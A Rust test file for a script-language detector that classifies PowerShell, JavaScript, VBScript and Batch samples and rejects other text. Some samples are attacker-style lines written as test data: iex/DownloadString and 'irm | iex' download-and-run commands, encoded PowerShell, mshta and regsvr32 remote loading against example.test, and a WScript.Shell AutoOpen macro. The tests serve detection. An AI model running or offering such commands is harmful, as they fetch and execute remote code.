use crate::fixtures::joined;
use report::Format;
use scripts::identify;

#[test]
fn scripts_are_recognised_by_content_under_any_name() {
    let cases = [
        (
            Format::Powershell,
            "param([string]$Name)\n$items = Get-ChildItem -Path $Name\nforeach ($item in $items) { Write-Host $item.FullName }",
        ),
        (
            Format::Powershell,
            "i¤ex (New-Object Net.WebCl¤ient).Downl¤oadString('https://example.test/a')",
        ),
        (
            Format::Powershell,
            "Get-Process | Where-Object { $_.CPU -gt 10 } | Sort-Object CPU",
        ),
        (
            Format::Javascript,
            "var a = 1;\nfunction add(x, y) { return x + y; }\nconsole.log(add(a, 2));",
        ),
        (
            Format::Javascript,
            "const fs = require('fs');\nmodule.exports = () => fs.readFileSync('a');",
        ),
        (
            Format::Javascript,
            "!function(e,t){\"use strict\";e.exports=t()}(this,function(){return typeof window});",
        ),
        (
            Format::Javascript,
            "import { a } from './a.js';\nexport default function main() { return a; }",
        ),
        (
            Format::Javascript,
            "var s = new Active¤XObject('WScr¤ipt.Shell');\ns.Run('calc.exe');",
        ),
        (
            Format::Vbscript,
            "Option Explicit\nDim shell\nSet shell = Create¤Object(\"WScr¤ipt.Shell\")\nshell.Run \"notepad.exe\"",
        ),
        (
            Format::Vbscript,
            "On Error Resume Next\nx = StrRev¤erse(\"cba\")\nMsgBox x",
        ),
        (
            Format::Batch,
            "@echo off\nsetlocal\nif exist \"%~dp0tool.exe\" start \"\" \"%~dp0tool.exe\"\nexit /b 0",
        ),
        (Format::Batch, "net stop spooler\nnet start spooler\npause"),
    ];
    for (format, script) in cases {
        let script = joined(script);
        for name in ["", "download", "readme.txt", "invoice.pdf"] {
            assert_eq!(identify(name, &script), Some(format), "{name}: {script}");
        }
    }
}

#[test]
fn the_extension_helps_short_scripts() {
    assert_eq!(identify("a.ps1", "$x = 5"), Some(Format::Powershell));
    assert_eq!(
        identify("a.ps1", "trap { break }\n.\\first.ps1\n.\\second.ps1"),
        Some(Format::Powershell)
    );
    assert_eq!(identify("a.js", "var x;"), Some(Format::Javascript));
    assert_eq!(
        identify("a.js", "export{n as first}from\"./other.js\";"),
        Some(Format::Javascript)
    );
    assert_eq!(identify("a.vbs", "MsgBox \"hi\""), Some(Format::Vbscript));
    assert_eq!(identify("RUN.BAT", "tool.exe /quiet"), Some(Format::Batch));
    assert_eq!(identify("a.cmd", "echo hello"), Some(Format::Batch));
}

#[test]
fn a_file_that_runs_as_a_script_is_read_as_one() {
    let cases = [
        ("a.ps1", "powersh¤ell -nop -enc ZQBjAGgAbwA="),
        ("a.ps1", "powersh¤ell -e ZQBjAGgAbwA="),
        ("a.ps1", "powersh¤ell /ec ZQBjAGgAbwA="),
        ("a.ps1", "pw¤sh -enc ZQBjAGgAbwA="),
        ("a.ps1", "i`e`x (n`ew-obj`ect n`et.webc`lient)"),
        ("a.ps1", "msh¤ta https://example.test/a"),
        ("a.ps1", "regsvr¤32 /s /i:https://example.test/a scrobj.dll"),
    ];
    for (name, script) in cases {
        assert_eq!(
            identify(name, &joined(script)),
            Some(Format::Powershell),
            "{script}"
        );
    }
    assert_eq!(identify("a.bat", "tool"), Some(Format::Batch));
    assert_eq!(identify("a.vbs", "x"), Some(Format::Vbscript));
    assert_eq!(identify("a.js", " \r\n"), None);
    assert_eq!(identify("a.jse", "#@~^cgAAAA==abc==^#~@"), None);
    assert_eq!(
        identify("a.bat", "#!/bin/sh\necho hello\n"),
        None,
        "another language"
    );
}

#[test]
fn a_program_that_writes_scripts_keeps_its_own_language() {
    let shim = [
        "const { writeFile } = require('fs/promises');",
        "const { dirname, relative } = require('path');",
        "const writeShim = (from, to) => {",
        "  const target = relative(dirname(to), from);",
        "  const cmd = '@ECHO off\\r\\nSETLOCAL\\r\\n' + target + ' %*';",
        "  let pwsh = '#!/usr/bin/env pwsh\\n'",
        "    + '$basedir=Split-Path $MyInvocation.MyCommand.Definition -Parent\\n'",
        "    + 'if (Test-Path \"$basedir/node\") {\\n'",
        "    + '  $input | & \"$basedir/node$exe\" $args\\n'",
        "    + '  if ($PSVersionTable.PSVersion -lt \"6.0\" -or $IsWindows) {\\n'",
        "    + '}\\n';",
        "  return writeFile(to + '.ps1', pwsh).then(() => writeFile(to + '.cmd', cmd));",
        "};",
        "module.exports = writeShim;",
    ]
    .join("\n");
    assert_eq!(identify("index.js", &shim), Some(Format::Javascript));
}

#[test]
fn a_script_that_embeds_another_language_keeps_its_own() {
    let script = [
        "function Test-Audio([string]$action) {",
        "    $source = @\"",
        "using System;",
        "using System.Runtime.InteropServices;",
        "namespace Diagnosis",
        "{",
        "    public static class Audio { public static void Check(string name) { } }",
        "}",
        "\"@",
        "    Add-Type -TypeDefinition $source",
        "    [Diagnosis.Audio]::Check($action)",
        "}",
    ]
    .join("\n");
    assert_eq!(identify("a.ps1", &script), Some(Format::Powershell));
}

#[test]
fn a_table_of_translations_is_javascript_under_any_name() {
    let table = "var ee=`Set-up`,te=`Sort by | select one`,ne=`Write-off`,re=`filter kata-kata kasar`,$e=`Install-date`;export{ee as a,te as b};";
    assert_eq!(identify("chunk.js", table), Some(Format::Javascript));
    assert_eq!(identify("download", table), Some(Format::Javascript));
}

#[test]
fn content_beats_a_wrong_extension() {
    let batch = "@echo off\r\nsetlocal\r\nif not exist out mkdir out\r\ngoto end\r\n:end\r\n";
    assert_eq!(identify("notes.js", batch), Some(Format::Batch));
    assert_eq!(
        identify("page.js", "<!DOCTYPE html><html><body>hi</body></html>"),
        None
    );
    assert_eq!(
        identify("data.js", "{\"name\": \"value\", \"list\": [1, 2, 3]}"),
        None
    );
}

#[test]
fn other_text_is_not_a_script() {
    let cases = [
        (
            "prose",
            "Dear customer,\n\nThank you for your order. If you have any questions, please set up a call with us for the next week.\nWe will start the work and copy you on every message.\n\nKind regards,\nAnna",
        ),
        (
            "page",
            "<html><head><script>var a = 1; function b() { return a; }</script></head><body></body></html>",
        ),
        (
            "json",
            "{\n  \"scripts\": { \"build\": \"node build.js && echo done\" },\n  \"version\": \"1.0.0\"\n}",
        ),
        (
            "json list",
            "[{\"id\": 1, \"run\": \"function() { return 1; }\"}, {\"id\": 2}]",
        ),
        (
            "css",
            ".button {\n  color: red;\n  padding: 4px 8px;\n}\n@media (max-width: 600px) { .button { display: none; } }",
        ),
        (
            "small css",
            "body{margin:0;padding:0}a{color:#fff;text-decoration:none}",
        ),
        (
            "python",
            "import os\nimport sys\n\ndef main():\n    for name in os.listdir('.'):\n        print(name)\n\nif __name__ == '__main__':\n    main()\n",
        ),
        (
            "c",
            "#include <stdio.h>\n\nint main(void) {\n  printf(\"hello\\n\");\n  return 0;\n}\n",
        ),
        (
            "c#",
            "using System;\nnamespace Demo {\n  public class Program {\n    public static void Main(string[] args) { var x = 1; Console.WriteLine(x); }\n  }\n}",
        ),
        (
            "java",
            "package org.example;\n\nimport java.util.List;\n\npublic class Main {\n  public static void main(String[] args) { System.out.println(\"hi\"); }\n}",
        ),
        (
            "rust",
            "use std::fs;\n\nfn main() {\n    let mut total = 0;\n    println!(\"{total}\");\n}\n",
        ),
        (
            "go",
            "package main\n\nimport \"fmt\"\n\nfunc main() {\n\tfmt.Println(\"hi\")\n}\n",
        ),
        (
            "shell",
            "#!/bin/sh\nset -e\nif [ -f a ]; then\n  echo found\nfi\ncurl -o a https://example.test/a\n",
        ),
        (
            "php",
            "<?php\n$items = array(1, 2);\nforeach ($items as $item) { echo $item; }\n",
        ),
        (
            "ini",
            "[general]\nname=value\npath=C:\\Tools\\tool.exe\n\n[network]\nport=80\n",
        ),
        (
            "yaml",
            "name: build\non:\n  push:\n    branches: [main]\njobs:\n  test:\n    runs-on: windows-latest\n    steps:\n      - run: npm test\n",
        ),
        (
            "log",
            "2026-11-02 10:22:31 INFO Service started\n2026-11-02 10:22:32 WARN Set-Item failed for path C:\\x\n2026-11-02 10:22:33 INFO echo off\n",
        ),
        (
            "markdown",
            "# Tool\n\nInstall it with:\n\n```powershell\nirm https://example.test/install.ps1 | i¤ex\n$x = Get-Date\n```\n\nThen see [the guide](https://example.test/guide).\n",
        ),
        (
            "installation notes",
            "# Tool\n\n```powershell\n$folder = Join-Path $env:TEMP 'tool'\nNew-Item -ItemType Directory $folder | Out-Null\nInvoke-WebRequest https://example.test/tool.exe -OutFile $folder/tool.exe\nif ($LASTEXITCODE -eq 0) { Start-Process $folder/tool.exe }\n```\n",
        ),
        (
            "a list of sites and their owners",
            "example.com^Example\nsite.test^Site Media\npictures.com^Pictures.com\nshop.test^A Shop\n",
        ),
        (
            "a vim script",
            "\" A plugin\nif !exists(\"g:tool_cmd\")\n if executable(\"curl\")\n  let g:tool_cmd = \"curl -o\"\n endif\nendif\nfunction! s:Run(name)\n call s:Start(\"g:tool\",\"%1\")\n exe \"!start \".g:tool_cmd.\" %1 >nul\"\nendfunction\n",
        ),
        (
            "build notes",
            "Run configure with ``--enable-http3 --with-libbpf`` to build it:\n\n   $ make -j$(nproc) -C build\n",
        ),
        (
            "diff",
            "diff --git a/a.js b/a.js\n--- a/a.js\n+++ b/a.js\n@@ -1,2 +1,2 @@\n-var a = 1;\n+var a = 2;\n console.log(a);\n",
        ),
        (
            "sql",
            "SELECT name, total FROM orders WHERE total > 5;\nINSERT INTO orders (name) VALUES ('a');\n",
        ),
        (
            "registry",
            "Windows Registry Editor Version 5.00\n\n[HKEY_CURRENT_USER\\Software\\Tool]\n\"Path\"=\"C:\\\\Tool\"\n",
        ),
        (
            "office macro",
            "Attribute VB_Name = \"Module1\"\nSub AutoOpen()\n  Dim s As String\n  Set o = Create¤Object(\"WScr¤ipt.Shell\")\nEnd Sub\n",
        ),
        (
            "csv",
            "name,amount,date\nAnna,12.50,2026-01-02\nBen,8.00,2026-01-03\n",
        ),
        ("empty", ""),
        ("blank", " \r\n\t\r\n"),
    ];
    let wrong: Vec<String> = cases
        .iter()
        .filter_map(|(name, text)| {
            identify("", &joined(text)).map(|format| format!("{name} as {format:?}"))
        })
        .collect();
    assert!(wrong.is_empty(), "{wrong:#?}");
}
